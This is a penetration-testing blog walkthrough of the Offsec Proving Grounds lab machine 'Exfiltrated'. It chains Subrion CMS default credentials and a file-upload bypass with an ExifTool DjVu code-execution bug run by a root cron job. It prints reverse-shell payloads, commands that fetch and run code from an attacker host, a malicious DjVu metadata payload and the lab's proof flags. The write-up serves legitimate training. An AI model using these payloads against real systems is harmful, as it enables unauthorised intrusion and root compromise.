---
layout: post
title: "Offsec Proving Grounds - Exfiltrated Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-21
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux]
img: ":2025-12-21-exfiltrated/Pasted-image-20251221151659.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Exfiltrated — Proving Grounds

**IP:** 192.168.235.163  
**OS:** Linux (Ubuntu)  
**Stack:** Apache 2.4.41, Subrion CMS 4.2.1, ExifTool  
**Vulnerability chain:** Subrion default creds → CVE-2018-19422 authenticated file upload → www-data shell → root cron ExifTool (CVE-2021-22204) → root

---

## Overview

Exfiltrated chains two CVEs across two completely different applications. You get in through Subrion CMS using an authenticated file upload bypass, which is straightforward once you notice the default credentials are still set. The escalation is where it gets interesting — a root-owned cron job runs ExifTool against the same upload directory you can write to, and ExifTool has its own code execution vulnerability buried in how it parses DjVu metadata. It's a good box for learning to trace what root processes are touching and working backwards from there.

---

## Reconnaissance

### 2.1 Port Scan

```bash
export ip=192.168.235.163
rustscan -a $ip -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH |
| 80/tcp | HTTP | Apache 2.4.41 (Subrion CMS) |

The nmap scan revealed that port 80 redirected to `exfiltrated.offsec`. I added this to `/etc/hosts` before continuing:

```bash
echo "192.168.235.163 exfiltrated.offsec" >> /etc/hosts
```

The scan also revealed a `robots.txt` with several disallowed entries — notably `/panel/`, `/backup/`, `/cron/`, `/install/`, and `/uploads/`.

### 2.2 Service / Web Enumeration

I navigated to `http://exfiltrated.offsec/` and found a Subrion CMS landing page with a link to the admin dashboard at `/panel/`.

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221151659.png)

Navigating to `http://exfiltrated.offsec/panel/` confirmed the CMS version as **Subrion CMS v4.2.1**.

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221151858.png)

```bash
feroxbuster -u http://exfiltrated.offsec -C 403 405 503 -x php,txt,json,html -t 5
```

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221152407.png)

---

## Vulnerability Identification

Two attack surfaces identified:

1. **Subrion CMS 4.2.1 — Authenticated File Upload Bypass (CVE-2018-19422 / EDB-49876)** — the panel accepts `.phar` file uploads despite the extension appearing blocked. An authenticated attacker can upload a `.phar` webshell and request it directly, achieving remote code execution. Credentials: `admin:admin` (default).

2. **ExifTool arbitrary code execution via DjVu metadata (CVE-2021-22204)** — ExifTool parses DjVu files and evaluates metadata chunks without sanitisation. A malicious `ANTa` chunk containing a shell command is executed when ExifTool processes the file. Combined with a root-owned cron job running `exiftool` against the Subrion uploads directory, this provides a write-to-root execution path.

---

## Exploitation

### Step 1: Subrion Default Credential Login

I attempted default credentials at `/panel/` and logged in successfully:

| Username | Password |
|----------|----------|
| `admin` | `admin` |

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221152519.png)

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221152912.png)

### Step 2: CVE-2018-19422 — Authenticated File Upload Bypass → www-data Shell

I searched for a known exploit for this CMS version:

```bash
searchsploit subrion 4.2.1
searchsploit -m 49876
```

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221153746.png)

The exploit abuses a file upload bypass in Subrion CMS 4.2.1 that allows an authenticated attacker to upload a `.phar` webshell, achieving remote code execution. I ran it against the panel:

```bash
python3 49876.py -u http://exfiltrated.offsec/panel/ --user admin --pass admin
```

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221154109.png)

The exploit uploaded the webshell and dropped me into an interactive prompt as **www-data**. I upgraded to a full reverse shell by generating an ELF payload and serving it via Python:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f elf -o shell
python3 -m http.server 80
nc -lvnp 4444
```

From the webshell:

```bash
wget http://<LHOST>/shell -O /tmp/shell
chmod 777 /tmp/shell
/tmp/shell
```

I received a reverse shell:

```
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## Post-Exploitation / Local Enumeration

```bash
id && uname -a && cat /etc/passwd
find / -perm -4000 -type f 2>/dev/null
sudo -l
cat /etc/crontab
```

I checked `/etc/crontab` and found a root-owned job running every minute:

```
* * * * *   root    bash /opt/image-exif.sh
```

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221155045.png)

I examined the script:

```bash
cat /opt/image-exif.sh
```

```bash
#! /bin/bash
IMAGES='/var/www/html/subrion/uploads'
META='/opt/metadata'
FILE=`openssl rand -hex 5`
LOGFILE="$META/$FILE"

ls $IMAGES | grep "jpg" | while read filename;
do
    exiftool "$IMAGES/$filename" >> $LOGFILE
done
```

The script ran `exiftool` as root on every `.jpg` file in the Subrion uploads directory. Since I had write access to that directory as `www-data` (it was the same path used by the webshell exploit), this was directly exploitable.

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221155407.png)

---

## Privilege Escalation

### 6.1 Root — CVE-2021-22204 — ExifTool DjVu Metadata RCE via Root Cron

**CVE:** CVE-2021-22204 — **Reference:** https://www.exploit-db.com/docs/49881

ExifTool contains an arbitrary code execution vulnerability in its DjVu file format parser. A specially crafted DjVu file with a malicious `ANTa` metadata chunk executes arbitrary shell commands when parsed. Since the cron job ran `exiftool` as root on every `.jpg` in the uploads folder, I disguised a malicious DjVu file as a JPG to trigger code execution.

I installed the required build tool and created the payloads:

```bash
sudo apt-get install -y djvulibre-bin
```

`shell.sh` — reverse shell served from my machine:

```bash
#!/bin/bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<LHOST>",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

`exploit` — metadata payload that curls and executes `shell.sh`:

```
(metadata "\c${system ('curl http://<LHOST>/shell.sh | bash')};")
```

I built the malicious DjVu file and renamed it as a `.jpg`:

```bash
djvumake exploit.djvu INFO=0,0 BGjp=/dev/null ANTa=exploit
mv exploit.djvu exploit.jpg
```

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221160112.png)

I started a Python web server and a Netcat listener on port 4444:

```bash
python3 -m http.server 80
nc -lvnp 4444
```

Then uploaded the malicious file to the uploads directory from my `www-data` shell:

```bash
wget http://<LHOST>/exploit.jpg -O /var/www/html/subrion/uploads/exploit.jpg
```

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221164044.png)

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221164123.png)

I waited approximately one minute for the cron job to fire. When it did, `exiftool` parsed `exploit.jpg`, executed the metadata payload, and triggered my listener.

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221164736.png)

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221164751.png)

I received a shell as **root**.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
exfiltrated
root
d66e193336f5cca1bdc080a6c25d871f

inet 192.168.235.163/24
```

**local.txt:** `21d1a5578d4daffbf96c93ad699c2b5d`

![:img](:2025-12-21-exfiltrated/Pasted-image-20251221165516.png)

---

## What I Learned

**What worked:** Checking `/etc/crontab` early in post-exploitation. The cron job was obvious once I looked — root running exiftool every minute against a directory I could write to was the entire escalation path.

**What I got stuck on:** The DjVu payload format is non-obvious — you need `djvulibre-bin` installed and the `ANTa` metadata chunk uses a specific syntax that isn't immediately clear from the CVE description alone. Reading the full PoC before building the payload saved time.

**Key takeaway:** When you land as a web service account, immediately audit what root processes are touching your writable directories. Cron jobs are the most common and easiest to spot — `cat /etc/crontab` and `ls -la /etc/cron*` should be in your first five commands after landing a shell.

---

## References

- CVE-2018-19422 — Subrion CMS 4.2.1 File Upload Bypass
- EDB-49876 — https://www.exploit-db.com/exploits/49876
- CVE-2021-22204 — ExifTool DjVu Arbitrary Code Execution
- https://www.exploit-db.com/docs/49881
- CWE-434: Unrestricted Upload of File with Dangerous Type
- CWE-77: Command Injection
